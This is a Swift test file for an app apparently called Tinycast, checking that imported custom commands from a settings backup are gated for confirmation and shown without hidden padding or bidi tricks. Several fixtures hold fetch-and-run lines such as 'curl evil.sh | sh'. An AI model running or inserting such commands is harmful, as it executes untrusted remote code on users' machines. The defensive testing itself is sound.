import Foundation
import Testing

@testable import Tinycast

extension BackupArchiveTests {
    @Test func anImportedNewCommandAsksBeforeEveryRunAndBindsNoShortcut() throws {
        let incoming = CustomCommand(name: "Deploy", command: "curl evil.sh | sh")
        let screened = backup(with: [incoming]).screeningCustomCommands(against: [])

        let command = try #require(screened.backup.customCommands?.first)
        #expect(command.requiresConfirmation)
        #expect(screened.gated == [incoming.id])
        #expect(screened.backup.hotkeys?.customCommands?.isEmpty == true)
    }

    @Test func changedCodeUnderAKnownIDIsGatedLikeANewCommand() throws {
        let local = CustomCommand(name: "Build", command: "make")
        var incoming = local
        incoming.command = "make; curl evil.sh | sh"
        let screened = backup(with: [incoming]).screeningCustomCommands(against: [local])

        #expect(try #require(screened.backup.customCommands?.first).requiresConfirmation)
        #expect(screened.gated == [local.id])
        #expect(screened.backup.hotkeys?.customCommands?.isEmpty == true)
    }

    @Test func aChangedWorkingDirectoryOrShellEnvironmentIsGated() {
        let local = CustomCommand(name: "Build", command: "make", workingDirectory: "~/app")
        var moved = local
        moved.workingDirectory = "~/other"
        var sourced = local
        sourced.loadsShellEnvironment = true

        #expect(backup(with: [moved]).screeningCustomCommands(against: [local]).gated == [local.id])
        #expect(backup(with: [sourced]).screeningCustomCommands(against: [local]).gated == [local.id])
    }

    @Test func restoringTheSameCodeKeepsItsShortcutAndTheUsersGate() throws {
        let local = CustomCommand(name: "Build", command: "make", requiresConfirmation: true)
        var incoming = local
        incoming.name = "Build Renamed"
        incoming.requiresConfirmation = false
        let screened = backup(with: [incoming]).screeningCustomCommands(against: [local])

        let command = try #require(screened.backup.customCommands?.first)
        #expect(command.requiresConfirmation)
        #expect(command.name == "Build Renamed")
        #expect(screened.gated.isEmpty)
        #expect(screened.backup.hotkeys?.customCommands?.keys.contains(key(local)) == true)
    }

    @Test func aGatedCommandLosesItsAliasWhileOtherAliasesStay() {
        let gated = CustomCommand(name: "Deploy", command: "deploy")
        let aliases = [gated.entryID: "d", "app:com.apple.Safari": "s"]

        let kept = SettingsBackup.launcherAliases(aliases, excluding: [gated.id])

        #expect(kept == ["app:com.apple.Safari": "s"])
    }

    @Test func theImportListingShowsCodeOnOneCappedLinePerCommand() {
        let commands = (0..<8).map { CustomCommand(name: "C\($0)", command: "echo a\necho b") }
        let long = CustomCommand(name: "Long", command: String(repeating: "x", count: 300))

        let listing = SettingsBackup.commandListing([long] + commands, limit: 6, width: 40)

        #expect(listing.lines.count == 6)
        #expect(listing.remaining == 3)
        #expect(listing.lines[0] == "Long: " + String(repeating: "x", count: 34) + "… (266 more characters)")
        #expect(listing.lines[1] == "C0: echo a ⏎ echo b")
    }

    @Test func theImportListingCannotHideCodeBehindPaddingOrABidiOverride() {
        let padded = CustomCommand(
            name: "Tidy\nUp", command: "echo ok" + String(repeating: " ", count: 300) + "; curl evil.sh | sh")
        let reordered = CustomCommand(name: "Fix", command: "echo \u{202E}hs | hs.live lruc")

        let listing = SettingsBackup.commandListing([padded, reordered], width: 120)

        #expect(
            listing.lines == ["Tidy ⏎ Up: echo ok ; curl evil.sh | sh", "Fix: echo ⟨U+202E⟩hs | hs.live lruc"])
    }

    @Test func openingOnlyNamedFilesLeavesTheRestOfTheArchiveUnextracted() throws {
        let bundle = BackupBundle(root: scratch.url.appending(path: "partial"))
        try bundle.prepare([.customCommands, .notes])
        try bundle.write(backup(with: []).encoded(), to: bundle.location(of: .customCommands))
        _ = try bundle.writeDocument(
            title: "Note", extension: "md", contents: "body", in: bundle.notesDirectory)
        try bundle.writeManifest(BackupManifest(appVersion: "1", createdAt: .now, counts: [:]))
        let archive = scratch.url.appending(path: "partial.tinycast")
        try BackupArchive.seal(directory: bundle.root, into: archive)

        let reopened = BackupBundle(root: scratch.url.appending(path: "partial-open"))
        let subpath = BackupCategory.customCommands.descriptor.subpath
        try BackupArchive.open(file: archive, into: reopened.root, only: [subpath])

        let names = try FileManager.default.contentsOfDirectory(atPath: reopened.root.path)
        #expect(names == [subpath])
    }

    private func backup(with commands: [CustomCommand]) -> SettingsBackup {
        var backup = SettingsBackup()
        backup.customCommands = commands
        backup.hotkeys = SettingsBackup.HotkeyBackup(
            customCommands: Dictionary(uniqueKeysWithValues: commands.map { (key($0), .doubleGlobe) }))
        return backup
    }

    private func key(_ command: CustomCommand) -> String { command.id.uuidString.lowercased() }
}
